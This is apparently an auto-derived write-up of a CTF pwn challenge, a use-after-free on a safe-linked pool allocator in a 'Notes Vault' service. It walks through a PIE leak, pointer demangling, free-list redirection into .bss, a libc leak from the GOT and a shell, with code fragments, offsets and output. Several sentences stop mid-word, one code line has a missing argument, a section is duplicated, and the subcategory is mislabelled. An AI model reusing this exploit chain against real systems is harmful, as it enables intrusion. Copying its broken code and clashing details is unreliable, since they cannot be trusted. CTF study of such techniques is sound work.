# PWN#003 — UAF on a safe-linked pool allocator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC159812DCD48720`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN003.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN003.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

Get a shell on the remote host and read the flag. The service is a small "Notes Vault" menu: add, free, edit and view up to eight notes. Every connection starts with a banner that leaks an address: The handout is a non-stripped x86-64 PIE with a hand-written pool allocator for note contents. The container runs it as nobody from /challenge and the flag is at /flag/flag.txt.

## Concept

Get a shell on the remote host and read the flag. The service is a small "Notes Vault" menu: add, free, edit and view up to eight notes. Every connection starts with a banner that leaks an address: The handout is a non-stripped x86-64 PIE with a hand-written pool allocator for note contents. The container runs it as nobody from /challenge and the flag is at /flag/flag.txt.

## Objective

Reproduce the documented solution for PWN#003 — UAF on a safe-linked pool allocator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Free PIE leak
- The pool allocator and its leak oracle
- 3. Point the free list at `.bss` (the two-add trick)
- 5. libc base from the GOT

## Tools

netcat, python, pwntools, file

## Phases

### analysis: Free PIE leak

main prints printf("[debug] build id: %p\n", &main) before the first prompt, so the PIE slide is free: main sits at 0x1af8, default_formatter at 0x1512, and notes_storage at 0x40e0; all of them are directly addressable from the leak.

**Expected:** base = 0x55ebac004af8 - 0x1af8 = 0x55ebac003000

### analysis: The pool allocator and its leak oracle

palloc serves 0x20/0x40/0x80 requests from the per-class free lists, backed by the single arena tracked by pool/pool_cursor. pfree pushes the chunk onto the list of its class and stores a safe-linked next pointer in the first qword of the chunk: When the list is empty, next is NULL and the qword written at offset 0 of the freed chunk is simply rol(chunk, 13). Because the slot still points at that chunk, view reads the mangled word straight back and a single ror recovers the chunk address — a fre

**Expected:** mangle(next, chunk) = next ^ rol(chunk, 13)
...
raw = 0000020643ebba0a0000...   ->  ror(raw, 13) = 0x55d75a183010

### analysis: 3. Point the free list at `.bss` (the two-add trick)

edit(0, p64(slot0 ^ rol(P0, 13))) rewrites the free-list link through the UAF, so the head becomes slot0 = base + 0x40e0 (&notes_storage[0]). The note structs themselves live in .bss, so each add consumes exactly one 0x20-class chunk for the content. Two adds are enough: The 32 bytes written by the second add are p64(default_formatter) + p64(&notes_storage[1]) + p64(0x40) + b'C'*8, so slot 0 is rebuilt as {default_formatter, &notes_storage[1], 0x40}. Slot 0 now behaves as an editor for slot 1: e

```python
add(io, 1, 0x20, b'/bin/sh\x00')   # pops P0, installs head = &notes_storage[0]
add(io, 2, 0x20, )       # pops &notes_storage[0]; read() writes into slot 0's struct
```

**Expected:** 4343434343434343 10a09705b2550000 2000000000000000 127571dfb1550000
'C' * 8          P0               0x20             default_formatter

### analysis: 5. libc base from the GOT

free@GOT is at 0x3f88. Reading it gives free = libc + 0xa6240: The full symbol set (free/puts/write/printf/read/strtol/malloc/exit/setvbuf/ libc_start_main/stack_chk_fail) matched exactly one entry on libc.rip: md5sum /challenge/libc.so.6 on the target returned the same 30fb6243b858286a539e86a67bf48cfa, so the offsets are exact. /bin/sh is not needed from libc — the string is already staged in the pool chunk P0 by step 3.

Documented artifact:
{ "id": "libc6_2.42-13_amd64",
  "md5": "30fb6243b858286a539e86a67bf48cfa",
  "sha256": "60e497ccae98697a7aa6299c2c1cc4c248a6fb901341d1a2ac0da6f7485e2f27",
  "symbols": { "system": "0x54790", "str_bin_sh": "0x1aaea4", "free": "0xa6240" } }

**Expected:** free = 0x7f77c2720240  libc_base = 0x7f77c267a000

### analysis: Result

The chain gives a shell as nobody in /challenge: Reading the flag over that shell: Byte-exact confirmation of the file (/flag/flag.txt, 47 bytes, with a trailing newline):

**Expected:** [+] Opening connection to {target_ip} on port 5002: Done
[*] binary base = 0x55555d419000
[*] pool = 0x555597551010
[*] free = 0x7f77c2720240  libc_base = 0x7f77c267a000
[*] post-exploit output: b''
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)

/challenge

total 2228
drwxr-xr-x 1 root root    4096 Oct 12 20:29 .
drwxr-xr-x 1 root root    4096 Oct 13 18:53 ..
-rwxr-xr-x 1 root root  226104 Oct 12 20:25 ld-linux-x86-64.so.2
-rwxr-xr-x 1 root root 2014472 Oct 12 20:25 libc.so.6
-r-xr-xr-x 1 root root   21864 Oct 12 20:29 notes
...
<REDACTED_FLAG>
...
0000000   C   T   F   {   0   b   1   5   7   8   a   a   1   b   3   9
0000020   f   4   c   6   a   b   9   a   8   5   7   a   6   5   7   e
0000040   e   7   1   a   K   A   B   O   .   .   .   .   !   }  \n
0000057
47 /flag/flag.txt

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN003.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN003.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
